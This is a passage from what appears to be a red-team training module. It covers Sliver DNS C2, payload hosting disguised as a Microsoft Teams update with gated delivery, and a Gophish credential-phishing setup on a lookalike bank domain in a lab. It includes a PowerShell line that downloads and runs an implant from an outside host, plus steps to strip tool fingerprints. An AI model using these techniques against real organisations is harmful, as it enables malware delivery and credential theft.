udp     UNCONN   0        0          127.0.0.53%lo:53             0.0.0.0:*      users:(("systemd-resolve",pid=809,fd=12))                                      
tcp     LISTEN   0        4096       127.0.0.53%lo:53             0.0.0.0:*      users:(("systemd-resolve",pid=809,fd=13))
```

We can disable `systemd-resolved` and configure a static nameserver (in our case `rti-ns`), as recommended in [Sliver's documentation](https://sliver.sh/docs/?name=DNS+C2):

```shell
systemctl disable --now systemd-resolved
rm /etc/resolv.conf
printf 'nameserver 172.16.53.53\n' > /etc/resolv.conf
```

With the port freed up, we can go ahead and start a `DNS listener`. Note the trailing period at the end of the `h.vt-api.htb.` domain. Sliver expects the `fully qualified domain name (FQDN)` for all DNS-related commands, and leaving it out is a common mistake that leads to DNS C2 not working.

```shell
[10.129.245.240] sliver > dns -d h.vt-api.htb. -L 172.16.0.10

[*] Starting DNS listener with parent domain(s) [h.vt-api.htb.] ...

[*] Successfully started job #1
```

Similar to the last section, we will configure `iptables` rules to only allow incoming `53/udp` traffic from the DNS redirector (`rti-redir-dns`) and drop everything else.

```shell
iptables -A INPUT -p udp --dport 53 -s 172.16.0.30 -j ACCEPT
iptables -A INPUT -p udp --dport 53 -j DROP
iptables -L -n -v --line-numbers
Chain INPUT (policy ACCEPT 6 packets, 416 bytes)
num   pkts bytes target     prot opt in     out     source               destination         
1        0     0 ACCEPT     udp  --  *      *       172.16.0.30          0.0.0.0/0            udp dpt:53
2        0     0 DROP       udp  --  *      *       0.0.0.0/0            0.0.0.0/0            udp dpt:53

Chain FORWARD (policy ACCEPT 0 packets, 0 bytes)
num   pkts bytes target     prot opt in     out     source               destination         

Chain OUTPUT (policy ACCEPT 3 packets, 336 bytes)
num   pkts bytes target     prot opt in     out     source               destination
```

## Redirecting DNS Traffic

With the `Sliver DNS listener` configured, we will continue by configuring the DNS redirector (`rti-redir-dns`) to forward traffic. Since this redirector is an `Ubuntu` server as well, we will need to start by disabling `systemd-resolved` once again.

```shell
systemctl disable --now systemd-resolved
rm /etc/resolv.conf
printf 'nameserver 172.16.53.53\n' > /etc/resolv.conf
```

#### socat

The first way we will look at redirecting traffic is with `socat`, once again. We can use the following one-liner to proxy all incoming `53/udp` traffic (IPv4) to the `Sliver server`.

```shell
socat -T 15 UDP4-RECVFROM:53,reuseaddr,fork UDP4-SENDTO:172.16.0.10:53
```

With both the `listener` and `redirector` set up, generate a `DNS beacon implant`. Since DNS is a noisy channel, we will set a longer sleep/jitter interval with the `-S` and `-J` flags, respectively. Note the trailing period in `h.vt-api.htb.` once again.

```shell
[10.129.245.240] sliver > generate beacon -a amd64 -f exe -o windows -n h.vt-api.htb. -S 120 -J 30 -l

[*] Generating new windows/amd64 beacon implant binary (2m0s)
[!] Symbol obfuscation is disabled
[*] Build completed in 2m8s
[*] Implant saved to /home/william/Sliver/VARYING_SWIVEL.exe
```

With the implant generated, go ahead and upload it to `WRK01` and execute it as `e.jones`. If everything is set up correctly, you should get a beacon connection.

```shell
[10.129.245.240] sliver > jobs

 ID   Name   Protocol   Port   Domains       
==== ====== ========== ====== ===============
 1    dns    udp        53     h.vt-api.htb. 

[*] Beacon 5796ce44 VARYING_SWIVEL - n/a (WRK01) - windows/amd64 - Mon, 30 Nov 2026 15:38:26 PST

[10.129.245.240] sliver > use

[*] Active beacon VARYING_SWIVEL (5796ce44-1b6b-449b-9403-f606ac53baa5)

[10.129.245.240] sliver (VARYING_SWIVEL) > info

         Beacon ID: 5796ce44-1b6b-449b-9403-f606ac53baa5
              Name: VARYING_SWIVEL
          Hostname: WRK01
              UUID: 53aa3942-8e16-275d-1108-756c8f68d19f
          Username: GREYCLIFFBANK\e.jones
               UID: S-1-5-21-3308295626-2485611947-203555771-1107
               GID: S-1-5-21-3308295626-2485611947-203555771-513
               PID: 6392
                OS: windows
           Version: 10 build 19044 x86_64
            Locale: en-US
              Arch: amd64
         Active C2: dns://h.vt-api.htb.
    Remote Address: n/a
         Proxy URL: 
          Interval: 2m0s
            Jitter: 30s
     First Contact: Mon Nov 30 15:38:26 PST 2026 (8s ago)
      Last Checkin: Mon Nov 30 15:38:27 PST 2026 (7s ago)
      Next Checkin: Mon Nov 30 15:40:40 PST 2026 (in 2m6s)
```

#### iptables NAT

The other option we will look at for forwarding `DNS` traffic is `iptables`. For this to work, we will first need to enable `IP forwarding` on the redirector like so:

```shell
sed -i 's/#net.ipv4.ip_forward/net.ipv4.ip_forward/' /etc/sysctl.conf
sysctl --system
...SNIP...
* Applying /etc/sysctl.conf ...
net.ipv4.ip_forward = 1
```

After confirming IP forwarding is enabled with the second command, we will set up a [DNAT](http://linux-ip.net/html/nat-dnat.html) rule that rewrites the destination of incoming DNS packets to the C2 server, and a [MASQUERADE](https://www.geeksforgeeks.org/linux-unix/using-masquerading-with-iptables-for-network-address-translation-nat/) rule to route replies back through the redirector:

```shell
iptables -t nat -A PREROUTING -i ens192 -p udp --dport 53 -j DNAT --to-destination 172.16.0.10:53
iptables -t nat -A POSTROUTING -d 172.16.0.10 -p udp --dport 53 -j MASQUERADE
iptables -t nat -L
Chain PREROUTING (policy ACCEPT)
target     prot opt source               destination         
DNAT       udp  --  anywhere             anywhere             udp dpt:domain to:172.16.0.10:53

Chain INPUT (policy ACCEPT)
target     prot opt source               destination         

Chain OUTPUT (policy ACCEPT)
target     prot opt source               destination         

Chain POSTROUTING (policy ACCEPT)
target     prot opt source               destination         
MASQUERADE  udp  --  anywhere             172.16.0.10          udp dpt:domain
```

## Detection and OPSEC Considerations

![](images/module-544-031.png)

As previously stated, DNS C2 traffic is not very stealthy, and in fact, the technique is easily detected nowadays. Two things that defenders look for are:

- `Volume`: A machine making hundreds of queries to a single domain stands out in DNS logs. Long sleep times and minimal tasking can help to keep volume down.
- `Entropy/length`: Most queries carrying encoded data have long and random-looking subdomains that look nothing like normal domains. This is very hard to avoid without greatly sacrificing speed, and in the case of Sliver specifically, stealth is sacrificed to keep communication as fast as possible.

---
## Exercise

Set up a `DNS redirector` using `either option` shown in this section, and verify that an implant running on `WRK01` connects to the `Sliver server`. Once enough `DNS C2 traffic` has been logged by the nameserver, a flag will be made available at [http://10.129.245.217/flag.txt](http://10.129.245.217/flag.txt).

```shell
curl http://10.129.245.217/flag.txt
...SNIP...
```


# Payload Hosting and Delivery
---

In the previous sections, we built redirectors for `HTTPS` and `DNS` channels. Before an implant can call back, however, it needs to get onto the target. In this section, we will deploy a `payload server` behind an `HTTPS redirector` configured to restrict who exactly can download our payloads.

![](images/module-544-032.png)

#### Lab Reference

Once again, the `names`, `IP addresses`, and `credentials` for this section's VMs are listed in the table below. Similarly, the set of VMs is the same, so you should not have to spawn any VMs unless the previous set ran out of time or was shut down.

| Name | IP | Internal IP | Access | User | Password |
| -- | -- | -- | -- | -- | -- |
| `rti-sliver` | DHCP | `172.16.0.10` | SSH | `htb-student` | `redteaminfra` |
| `rti-redir-http` | DHCP | `172.16.0.20` | SSH | `htb-student` | `redteaminfra` |
| `rti-payload` | DHCP | `172.16.0.40` | SSH | `htb-student` | `redteaminfra` |
| `DC01` | - | `172.16.10.10` | - | - | - |
| `WRK01` | DHCP | `172.16.10.20` | RDP | `GREYCLIFFBANK\e.jones` | `Greycliff2026!` |
| `rti-blue-team` | DHCP | `172.16.10.40` | - | - | - |
| `rti-ns` | DHCP | `172.16.53.53` | [Web](http://10.129.245.217:5380) | `htb-student` | `redteaminfra` |

## Domain Registration

When picking out a domain for hosting payloads, it makes sense to choose one that a user would expect to download a file from (e.g., a `file sharing service`, `office suite`, or `CDN`.) In our example, we will use the domain `ms-teams-cdn.htb` with the pretext of delivering an update for [Microsoft Teams](https://www.microsoft.com/en-us/microsoft-teams/group-chat-software).

Whatever domain you chose, go ahead and create a new zone in [Technitium](http://10.129.245.217:5380), and create an `A` record pointing at the HTTPS redirector (`rti-redir-http`).

| Name | Type | TTL | Value |
| -- | -- | -- | -- |
| `static` | `A` | `3600` | `172.16.0.20` |

<div class="card bg-light mb-6">
  <div class="card-body">
    <p class="mb-0">
      <strong>Note:</strong> For the purposes of this section, the same HTTP redirector used for <code>HTTPS C2</code> traffic is reused to proxy requests to the payload server. On a real engagement, this should be a <code>separate server</code> in order to maintain <code>functional segregation</code>.
    </p>
  </div>
</div>

## Payload Server

The payload server itself is very simple. In our case, we will set up a `plain web server`, serving files from `/var/www/html` with a self-signed TLS certificate.

```shell
openssl req -x509 -newkey rsa:2048 -keyout /etc/ssl/private/payload.key -out /etc/ssl/certs/payload.crt -days 365 -nodes -subj "/CN=payload"
Generating a RSA private key
....+++++
.........................................+++++
writing new private key to '/etc/ssl/private/payload.key'
-----
```

On the payload server (`rti-payload`), create a new site configuration file (`/etc/apache2/sites-available/payload.conf`) with the following contents:

```apache
<VirtualHost *:443>
  ErrorLog ${APACHE_LOG_DIR}/error.log
  CustomLog ${APACHE_LOG_DIR}/access.log combined

  SSLEngine On
  SSLCertificateFile /etc/ssl/certs/payload.crt
  SSLCertificateKeyFile /etc/ssl/private/payload.key

  DocumentRoot /var/www/html
</VirtualHost>
```

Enable the site, verify the configuration is valid, and reload the `apache2` service to get the payload server up and running.

```shell
a2ensite payload
Enabling site payload.
To activate the new configuration, you need to run:
 systemctl reload apache2
apachectl configtest
AH00558: apache2: Could not reliably determine the server's fully qualified domain name, using 127.0.1.1. Set the 'ServerName' directive globally to suppress this message
Syntax OK
systemctl reload apache2
```

For demonstration purposes, copy one of the previously generated implants onto the payload server using [scp](https://man7.org/linux/man-pages/man1/scp.1.html). To continue the pretext of being a `Microsoft Teams` update binary, the payload is named `TeamsUpdate.exe` and placed two directories deep to make the URL more believable (and harder to fuzz).

```shell
ssh htb-student@10.129.245.220 "mkdir -p /var/www/html/stable/dd5f0035"
scp AVERAGE_EVOLUTION.exe htb-student@10.129.245.220:/var/www/html/stable/dd5f0035/TeamsUpdate.exe
ssh htb-student@10.129.245.220 "chmod 755 /var/www/html/stable/dd5f0035/TeamsUpdate.exe"
```

Before moving on, we should `disable directory listings` in the site configuration to ensure nobody can browse the available payloads. Add the following lines inside the `<VirtualHost>` block:

```apache
<Directory /var/www/html>
  Options -Indexes
</Directory>
```

When configured correctly, requesting directories should return `403 Forbidden`.

```shell
curl -k -v https://172.16.0.40
...SNIP...
< HTTP/1.1 403 Forbidden
< Date: Sat, 21 Nov 2026 02:35:55 GMT
< Server: Apache/2.4.41 (Ubuntu)
< Content-Length: 280
< Content-Type: text/html; charset=iso-8859-1
< 
<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>403 Forbidden</title>
</head><body>
<h1>Forbidden</h1>
<p>You do not have permission to access this resource.</p>
<hr>
<address>Apache/2.4.41 (Ubuntu) Server at 172.16.0.40 Port 443</address>
</body></html>
* Connection #0 to host 172.16.0.40:443 left intact
```

It is best practice to remove payloads as soon as they have served their purpose, so that they do not inadvertently fall into the hands of defenders.

<div class="card bg-light mb-6">
  <div class="card-body">
    <p class="mb-0">
      <strong>Note:</strong> Some C2 frameworks (e.g., <code>Sliver</code>) offer the ability to host files themselves. While convenient, it puts payload hosting on the C2 server, which defeats the principle of <code>functional segregation</code> and is therefore not recommended.
    </p>
  </div>
</div>

#### Restricting Traffic

As we did previously on the `Sliver server`, we will restrict incoming `443/tcp` traffic on the `payload server` to the redirector only (`rti-redir-http`).

```shell
iptables -A INPUT -p tcp --dport 443 -s 172.16.0.20 -j ACCEPT
iptables -A INPUT -p tcp --dport 443 -j DROP
iptables -L -n -v --line-numbers
Chain INPUT (policy ACCEPT 5 packets, 364 bytes)
num   pkts bytes target     prot opt in     out     source               destination         
1        0     0 ACCEPT     tcp  --  *      *       172.16.0.20          0.0.0.0/0            tcp dpt:443
2        0     0 DROP       tcp  --  *      *       0.0.0.0/0            0.0.0.0/0            tcp dpt:443

Chain FORWARD (policy ACCEPT 0 packets, 0 bytes)
num   pkts bytes target     prot opt in     out     source               destination         

Chain OUTPUT (policy ACCEPT 3 packets, 376 bytes)
num   pkts bytes target     prot opt in     out     source               destination
```

## Basic Apache Redirector

We will start with a basic Apache redirector which `proxies all traffic` to the payload server, and then build out our `mod_rewrite` rules. First, let us generate a new self-signed certificate to be used by the redirector. Again, in a real engagement you would want to use a certificate generated by a trusted CA, such as [Let's Encrypt](https://letsencrypt.org).

```shell
openssl req -x509 -newkey rsa:2048 -keyout /etc/ssl/private/static.ms-teams-cdn.htb.key -out /etc/ssl/certs/static.ms-teams-cdn.htb.crt -days 365 -nodes -subj "/C=US/ST=WA/L=Redmond/O=Microsoft Corporation/CN=static.ms-teams-cdn.htb"
Generating a RSA private key
.......................+++++
.............................+++++
writing new private key to '/etc/ssl/private/static.ms-teams-cdn.htb.key'
-----
```

Next, create a new site configuration file (`/etc/apache2/sites-available/payload.conf`) with the following contents:

```apache
<VirtualHost *:80>
  ServerName static.ms-teams-cdn.htb
  Redirect permanent / https://static.ms-teams-cdn.htb
</VirtualHost>

<VirtualHost *:443>
  ServerName static.ms-teams-cdn.htb

  ErrorLog ${APACHE_LOG_DIR}/error.log
  CustomLog ${APACHE_LOG_DIR}/access.log combined

  SSLEngine On
  SSLCertificateFile /etc/ssl/certs/static.ms-teams-cdn.htb.crt
  SSLCertificateKeyFile /etc/ssl/private/static.ms-teams-cdn.htb.key

  SSLProxyEngine On
  SSLProxyVerify none
  SSLProxyCheckPeerCN off
  SSLProxyCheckPeerName off
  ProxyPreserveHost On

  RewriteEngine On
  RewriteRule ^.*$ "https://172.16.0.40%{REQUEST_URI}" [P,L]
</VirtualHost>
```

Enable the site, check that the syntax is valid, then reload the `apache` service to bring up the redirector.

```shell
a2ensite payload
Enabling site payload.
To activate the new configuration, you need to run:
 systemctl reload apache2
apachectl configtest
AH00558: apache2: Could not reliably determine the server's fully qualified domain name, using 127.0.1.1. Set the 'ServerName' directive globally to suppress this message
Syntax OK
systemctl reload apache2
```

To confirm everything is working so far, try downloading the payload from `WRK01`. Note that the first line disables certificate validation because a self-signed certificate is being used.

```powershell
PS C:\> [system.net.servicepointmanager]::servercertificatevalidationcallback = {$true};
PS C:\> (new-object net.webclient).downloadfile('https://static.ms-teams-cdn.htb/stable/dd5f0035/TeamsUpdate.exe', 'c:\users\e.jones\downloads\TeamsUpdate.exe')
PS C:\> start-process c:\users\e.jones\downloads\TeamsUpdate.exe
```

## Gated Delivery

As we did for the `HTTPS C2 redirector`, we want to configure the rewrite conditions for the payload redirector to restrict downloads to intended targets only. We touched on a few conditions previously, including `user agents`, `request methods` and `file extensions`. However, `mod_rewrite` is a powerful module that allows us to do much more.

#### Operating System and Device

In cases where a target might be running operating systems other than Windows, dynamically detecting the victim's OS and serving a matching payload can be very useful. For example, consider a payload server storing files like this:

```shell
tree /var/www/html
/var/www/html
├── android
│   └── TeamsUpdate.apk
├── macos
│   └── TeamsUpdate.dmg
└── windows
    └── TeamsUpdate.exe

3 directories, 3 files
```

The following `conditions` and `rules` can be used to ensure that an appropriate payload is served based on the user agent supplied in the request:

```apache
# Windows user agent
RewriteCond %{HTTP_USER_AGENT} "Windows NT" [NC]
RewriteRule ^.*$ "https://172.16.0.40/windows/TeamsUpdate.exe" [P]

# macOS user agent
RewriteCond %{HTTP_USER_AGENT} "Macintosh" [NC]
RewriteRule ^.*$ "https://172.16.0.40/macos/TeamsUpdate.dmg" [P]

# Android user agent
RewriteCond %{HTTP_USER_AGENT} "Android" [NC]
RewriteRule ^.*$ "https://172.16.0.40/android/TeamsUpdate.apk" [P]

# Default case, redirect to decoy website
RewriteRule ^.*$ "https://www.microsoft.com/en-us/microsoft-teams" [R=302,L]
```

#### Source IP Address

If the target's egress IP range is known, a rewrite condition can be used instead of writing `iptables` rules:

```apache
# Check remote IP
RewriteCond expr "%{REMOTE_ADDR} -ipmatch '172.16.10.0/24'"
```

#### Time Window

As previously stated, payloads should be removed as soon as they are no longer necessary to avoid falling into the hands of defenders. This can be automated by defining a specific window of time during which the payload is available using `mod_rewrite`'s time variables (`%{TIME}`, `%{TIME_HOUR}`, etc.). For example, the lines below restrict the redirector to proxy traffic only between `2026-11-20 09:00` and `13:00` (server time):

```apache
# Check server time
RewriteCond %{TIME} >20261120090000
RewriteCond %{TIME} <20261120130000
```

#### One-Time and Expiring Links

Taking the idea further, if each target is given a link containing a unique token, [RewriteMap](https://httpd.apache.org/docs/current/rewrite/rewritemap.html) can be used to set up download URLs that work exactly `one time`. Once the payload has been downloaded, anyone following the same link can be redirected to a decoy website. To do this, we first create a file containing a list of valid tokens:

```shell
cat /etc/apache2/payload_tokens.txt
efa471f8-3acc-4605-968e-84cc958e981c VALID
1d439186-d03b-46d0-8b19-e968fde3749d VALID
```

Then, we add the following lines to our site configuration to check whether the token supplied in the URL's `_version` query parameter matches a token in the file.

```apache
# Check for valid token
RewriteMap tokens "txt:/etc/apache2/payload_tokens.txt"
RewriteCond %{QUERY_STRING} (?:^|&)_version=([a-f0-9\-]+)
RewriteCond ${tokens:%1|INVALID} =VALID
```

The `%1` in the third line references the token group in the RegEx (`([a-f0-9\-]+)`) captured in the second line. To make the links single-use, a small script could monitor the `access.log` file and update or remove the list of tokens when a successful download is detected. Apache picks up changes to `txt:` maps automatically, without having to restart the server. Implementing such a script is left as an exercise to the reader.

```shell
tail /var/log/apache2/access.log | grep '_version'
172.16.10.20 - - [21/Nov/2026:03:44:27 +0000] "GET /stable/dd5f0035/TeamsUpdate.exe?_version=efa471f8-3acc-4605-968e-84cc958e981c HTTP/1.1" 200 17150732 "-" "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/157.0.0.0 Safari/537.36 Edg/157.0.0.0"
```

#### Proof of a Real Browser

Some automated scanners and sandboxes do not execute JavaScript, and so in an attempt to limit downloads to real browsers, a landing page could be developed to `set a cookie` before redirecting to the payload, and we could have our redirector check if the cookie exists like so:

```apache
# Check for cookie
RewriteCond %{HTTP_COOKIE} "_ms_dl=1"
```

A minimal landing page to achieve this might look like this:

```js
const params = new URLSearchParams(window.location.search);
if (params.has("v")) {
    document.cookie = "_ms_dl=1; path=/; max-age=300; SameSite=Lax; Secure";
    window.location = "/stable/dd5f0035/TeamsUpdate.exe?_version=" + params.get("v");
}
```

---
## Exercise

Generate an `HTTPS beacon EXE with symbol obfuscation disabled`, and host it on the payload server (`rti-payload`). Then, configure the HTTP redirector (`rti-redir-http`) using any domain you choose so that:

- The payload is served `once`, if the requesting user agent `contains the string "Firefox"`
- Subsequent (identical) requests should be redirected to the decoy site: `https://academy.hackthebox.com`

Once the setup is verified, send a valid payload download URL to the challenge API (`rti-blue-team`) as shown below. If all checks pass, the response will return the flag.

```shell
curl http://10.129.245.249:5000/challenge --json '{"id":2, "url":"https://static.ms-teams-cdn.htb/stable/dd5f0035/TeamsUpdate.exe?_version=efa471f8-3acc-4605-968e-84cc958e981c"}'
{"flag":"...SNIP..."}
```

If any checks fail, you will get an error message containing a hint to point you in the right direction.


# Introduction to Gophish
---

`Phishing` remains one of the most common ways for attackers to gain `initial access`. In this section, we will build our first piece of phishing infrastructure, focusing on `sending` phishing emails and tracking results with [Gophish](https://getgophish.com).

#### Lab Reference

This section uses the following five VMs:

| Name | IP | Internal IP | Access | User | Password |
| -- | -- | -- | -- | -- | -- |
| `rti-redir-http` | DHCP | `172.16.0.20` | SSH | `htb-student` | `redteaminfra` |
| `rti-gophish` | DHCP | `172.16.0.50` | [Web](https://10.129.245.237:3333) | `htb-student` | `redteaminfra` |
| `rti-mail` | DHCP | `172.16.15.10` | [Web](https://10.129.245.239) | `htb-student@greycliffbank.htb` | `redteaminfra` |
| `rti-smtp` | DHCP | `172.16.25.25` | SSH | `htb-student` | `redteaminfra` |
| `rti-ns` | DHCP | `172.16.53.53` | [Web](http://10.129.245.217:5380) | `htb-student` | `redteaminfra` |

## Gophish

`Gophish` is a popular open-source phishing framework that provides a web interface for managing everything a phishing campaign needs:

- [Sending Profiles](https://docs.getgophish.com/user-guide/building-your-first-campaign/creating-the-sending-profile): The SMTP servers emails are sent through.
- [Email Templates](https://docs.getgophish.com/user-guide/building-your-first-campaign/creating-the-template): Templates for emails that can be dynamically generated per-target with a number of variables.
- [Landing Pages](https://docs.getgophish.com/user-guide/building-your-first-campaign/creating-the-landing-page): The pages targets are directed to after following the link they were sent.
- [Users and Groups](https://docs.getgophish.com/user-guide/building-your-first-campaign/importing-groups): Lists of targets including names, positions, and email addresses.
- [Campaigns](https://docs.getgophish.com/user-guide/building-your-first-campaign/launching-the-campaign): Projects that tie all the above together and gather statistics and submitted credentials.

`Gophish` runs two web servers: the `admin server` (the management interface, `:3333/tcp` by default) and the `phish server` (landing pages with tracking for clicked links and opened emails, `:80/tcp` by default). By default, the admin server listens locally only, though in our lab it has been exposed for convenience.

<div class="card bg-light mb-6">
  <div class="card-body">
    <p class="mb-0">
      <strong>Note:</strong> Gophish's latest release (<a href="https://github.com/gophish/gophish/releases/tag/v0.12.1">0.12.1</a>) is already four years old at the time of writing. That said, Gophish remains a popular and effective tool.
    </p>
  </div>
</div>

#### Removing IOCs and Compiling Gophish

A default `Gophish` installation contains several well-known fingerprints that `email security products` and `threat hunters` commonly [look for](https://cybercx.co.nz/blog/identifying-gophish-servers/), including:

- The `X-Gophish-Contact` header within emails.
- The `X-Gophish-Signature` header within webhook requests.
- The `X-Server: gophish` header in phish server responses (also returned by Gophish's [transparency feature](https://github.com/gophish/gophish/issues/1057)).
- The `rid` parameter (recipient ID) in every generated link.

SSH into `rti-gophish`, replace these values in the source code, and recompile `Gophish` with the following commands. Note that we have renamed the `rid` parameter to `account`, which we will need to remember later when setting up our redirector.

```shell
systemctl stop gophish
cd /opt/gophish
find . -type f -name '*.go' -exec sed -i 's/X-Gophish-Contact/X-Contact/g' {} +
find . -type f -name '*.go' -exec sed -i 's/X-Gophish-Signature/X-Signature/g' {} +
sed -i 's/const ServerName = "gophish"/const ServerName = "mail"/' config/config.go
sed -i 's/const RecipientParameter = "rid"/const RecipientParameter = "account"/' models/campaign.go
go build
systemctl start gophish
```

## Practical Demonstration

Let us set up the infrastructure for, and then run, a simple phishing campaign against `Greycliff Bank`. We will use Gophish to send mail via a simulated `email delivery service` to our targets at `Greycliff Bank`, who will then interact with our phishing server/landing page (via an `HTTP redirector`).

![](images/module-544-033.png)

#### Domain Registration

Before anything else, we need to decide on two domains: the domain we will `send phishing emails from`, and the domain we will `drive targets to`, to harvest their credentials. In our example, we will pretend to be `Greycliff Bank Support` emailing targets about a new phone number being added to their account. To go along with this, we will pick a `lookalike` of Greycliff Bank's "real" domain (`greycliffbank.htb`) with a single letter omitted (`greyclifbank.htb`). This lets us send emails from `accounts@greyclifbank.htb` and use landing page URLs like `https://login.greyclifbank.htb/...`

Create a new zone called `greyclifbank.htb` in [Technitium](http://10.129.245.217:5380/), then add an `A` record pointing to the `HTTP redirector` for our landing page:

| Name | Type | TTL | Data |
| -- | -- | -- | -- |
| `login` | `A` | `3600` | `172.16.0.20` |

#### SPF, DKIM, and DMARC

[SPF](https://mxtoolbox.com/dmarc/spf/what-is-an-spf-record), [DKIM](https://mxtoolbox.com/dmarc/dkim/what-is-a-dkim-record), and [DMARC](https://mxtoolbox.com/dmarc/details/what-is-a-dmarc-policy) are `email authentication protocols` that utilize `DNS TXT` records on the domain used to send mail:

- `SPF (Sender Policy Framework)` records list the servers authorized to send email for the domain.
- `DKIM (DomainKeys Identified Mail)` records store public keys that recipients use to verify cryptographic signatures contained in email headers.
- `DMARC (Domain-based Message Authentication, Reporting & Conformance)` records instruct receiving servers on how to handle messages when SPF and/or DKIM checks fail.

Major mailbox providers increasingly treat authentication as `mandatory`. [Google](https://www.google.com/) and [Yahoo](https://www.yahoo.com/) have required `SPF, DKIM, and DMARC` from bulk senders since `February 2024`, and [Microsoft](https://www.microsoft.com) began enforcing similar requirements in [May 2025](https://www.spamresource.com/2025/04/microsoft-joins-club-top-four-b2c-mbps.html).

#### Email Delivery Services

You may have noticed in the diagram above that we are using a simulated email delivery service rather than setting up our own SMTP server to send the phishing emails. There are two main reasons for this:

- Most cloud providers block outbound SMTP (port `25` especially). [DigitalOcean](https://docs.digitalocean.com/support/why-is-smtp-blocked/), for example, blocks ports `25`, `465`, and `587` on all [Droplets](https://www.digitalocean.com/products/droplets) by default, which is why many delivery services accept connections on port `2525`.
- A fresh VPS IP address has `at best no reputation, and at worst a poor one inherited from a previous user`, whereas established email services maintain trusted sending infrastructure that is far less likely to get emails immediately flagged as spam.

Popular email delivery services include [Mailgun](https://www.mailgun.com), [SendGrid](https://www.twilio.com/en-us/sendgrid), [Postmark](https://postmarkapp.com), [Brevo](https://www.brevo.com), and [SMTP2GO](https://www.smtp2go.com/).

<div class="card bg-light mb-6">
  <div class="card-body">
    <p class="mb-0">
      <strong>Note:</strong> Many email delivery services <code>prohibit phishing (including authorized simulations)</code>,and will suspend reported accounts. Some providers allow it with prior approval, which should be clarified <code>before</code> the engagement begins.
    </p>
  </div>
</div>

Just as with real providers, we need to register our sending domain, in this case with our simulated service `MailRevolver.htb`. SSH into `rti-smtp` and generate credentials and DNS records for the domain you chose previously. Make sure to add the TXT records to your domain in `Technitium`.

```shell
/opt/add-domain greyclifbank.htb
Sending domain:  greyclifbank.htb

SMTP settings (GoPhish sending profile)
 Host:      smtp.mailrevolver.htb:587   (STARTTLS; or smtp.mailrevolver.htb:465 for implicit TLS)
 Username:  postmaster@greyclifbank.htb
 Password:  jCZCFcFae4hnWqlnzJea
 From:      any address @greyclifbank.htb

DNS records to publish
 greyclifbank.htb. TXT  "v=spf1 include:_spf.mailrevolver.htb ~all"
 k1._domainkey.greyclifbank.htb. TXT  "v=DKIM1; k=rsa; p=MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEAzKH3ATdlKKzOTJekfNquuPoas+DolopAAtDVXUJXmxsKemtercgSuBxOxJ02yp1L9UDNMdbpBh0ZUAJwygMGnctBjPldOYq3Ue7moNB5ZdLudKM8G+IZJqtQBxeKCiIQDrLSymeG0H2Vik6PnF1Fl72vIOW9UfrMSXfq2esVwnAnDMto1dUt8YEh+wCByrnbwiV24q6YWnXYPucFIT7sQMy+g0X/Hw0Jn10ijGj+wSq1/Ysf7PvJwTO/dZv2XeAZ5xnnyVB/TKauxHz8AkSzdhNtzpu7KQPTw2RfBW3qtbe3s6GxOcW31Z/klhSZACgImzCTqYanTi+rNPmFf8PQSwIDAQAB"
 _dmarc.greyclifbank.htb. TXT  "v=DMARC1; p=none"

(saved to /etc/rti-smtp/domains/greyclifbank.htb.txt)
```

#### Sending Profiles

Log into `Gophish` and create a new sending profile using the credentials generated above, making sure to check the `Ignore Certificate Errors` option.

![](images/module-544-037.png)

Use the `Send Test Email` button to send a test message to yourself at `htb-student@greycliffbank.htb`. Then, access the [Roundcube](https://10.129.245.239) webmail interface hosted on `rti-mail`, log in, and confirm that the email arrived.

![](images/module-544-036.png)

#### Email Templates

Next, create an email template that fits your phishing pretext (e.g., an informational message about a new phone number with a link to reverse the change). Gophish supports text or HTML templates and allows for the use of the following template variables:

| Variable | Description |
|---|---|
| `{{.RId}}` | The target's unique ID |
| `{{.FirstName}}` | The target's first name |
| `{{.LastName}}` | The target's last name |
| `{{.Position}}` | The target's position |
| `{{.Email}}` | The target's email address |
| `{{.From}}` | The spoofed sender |
| `{{.TrackingURL}}` | The URL to the tracking handler |
| `{{.Tracker}}` | Alias for: `<img src="{{.TrackingURL}}"/>` |
| `{{.URL}}` | The phishing URL |
| `{{.BaseURL}}` | The base URL without path/rid parameter |

#### Landing Pages

Next, create a landing page. In our case, we want to serve the user a fake login page to gather their credentials, so we will select `Capture Submitted Data` and `Capture Passwords`. Ideally, `Redirect to` is set to somewhere believable (e.g., the real `Greycliff Bank` website), so that targets are less likely to become suspicious after "logging in".

![](images/module-544-035.png)

<div class="card bg-light mb-6">
  <div class="card-body">
    <p class="mb-0">
      <strong>Note:</strong> The form action in the screenshot above does not matter. Gophish overwrites it so that forms submit data to the same URL the target is currently viewing (including the recipient ID).
    </p>
  </div>
</div>

#### Users and Groups

Create a group containing the target users. In the example below, we added Elena Jones (`e.jones@greycliffbank.htb`), whose mailbox you can access using the same password she uses in AD.

![](images/module-544-034.png)

#### Landing Page Redirectors

Generated links and tracking pixels point directly to the `phish server`, so we will place it behind a redirector. Doing so lets us proxy only requests that resemble legitimate Gophish traffic while sending everyone else to a decoy website.

SSH into the redirector (`rti-redir-http`) and generate a certificate for the landing page domain. On a real engagement, you would obtain a trusted certificate (e.g., with [certbot](https://certbot.eff.org/)), but for our purposes we will use a self-signed certificate with the subject name `login.greyclifbank.htb`.

```shell
openssl req -x509 -newkey rsa:2048 -keyout /etc/ssl/private/login.greyclifbank.htb.key -out /etc/ssl/certs/login.greyclifbank.htb.crt -days 365 -nodes -subj "/CN=login.greyclifbank.htb"
Generating a RSA private key
.......................................................+++++
............+++++
writing new private key to '/etc/ssl/private/login.greyclifbank.htb.key'
-----
```

After generating the certificate, create a new site configuration file (`/etc/apache2/sites-available/phish.conf`) with the following contents. Note that the recipient parameter (the one we renamed to `account`) is checked before the request is proxied, and that the phish server listens over plain HTTP rather than HTTPS.

```apache
<VirtualHost *:443>
  ServerName login.greyclifbank.htb

  ErrorLog ${APACHE_LOG_DIR}/error.log
  CustomLog ${APACHE_LOG_DIR}/access.log combined

  SSLEngine On
  SSLCertificateFile /etc/ssl/certs/login.greyclifbank.htb.crt
  SSLCertificateKeyFile /etc/ssl/private/login.greyclifbank.htb.key

  ProxyPreserveHost On

  RewriteEngine On

  # Only requests carrying a recipient ID reach Gophish
  RewriteCond %{QUERY_STRING} (?:^|&)account=[a-zA-Z0-9]+(?:&|$)
  RewriteRule ^.*$ "http://172.16.0.50%{REQUEST_URI}" [P,L]

  # Redirect everyone else to Greycliff Bank's homepage
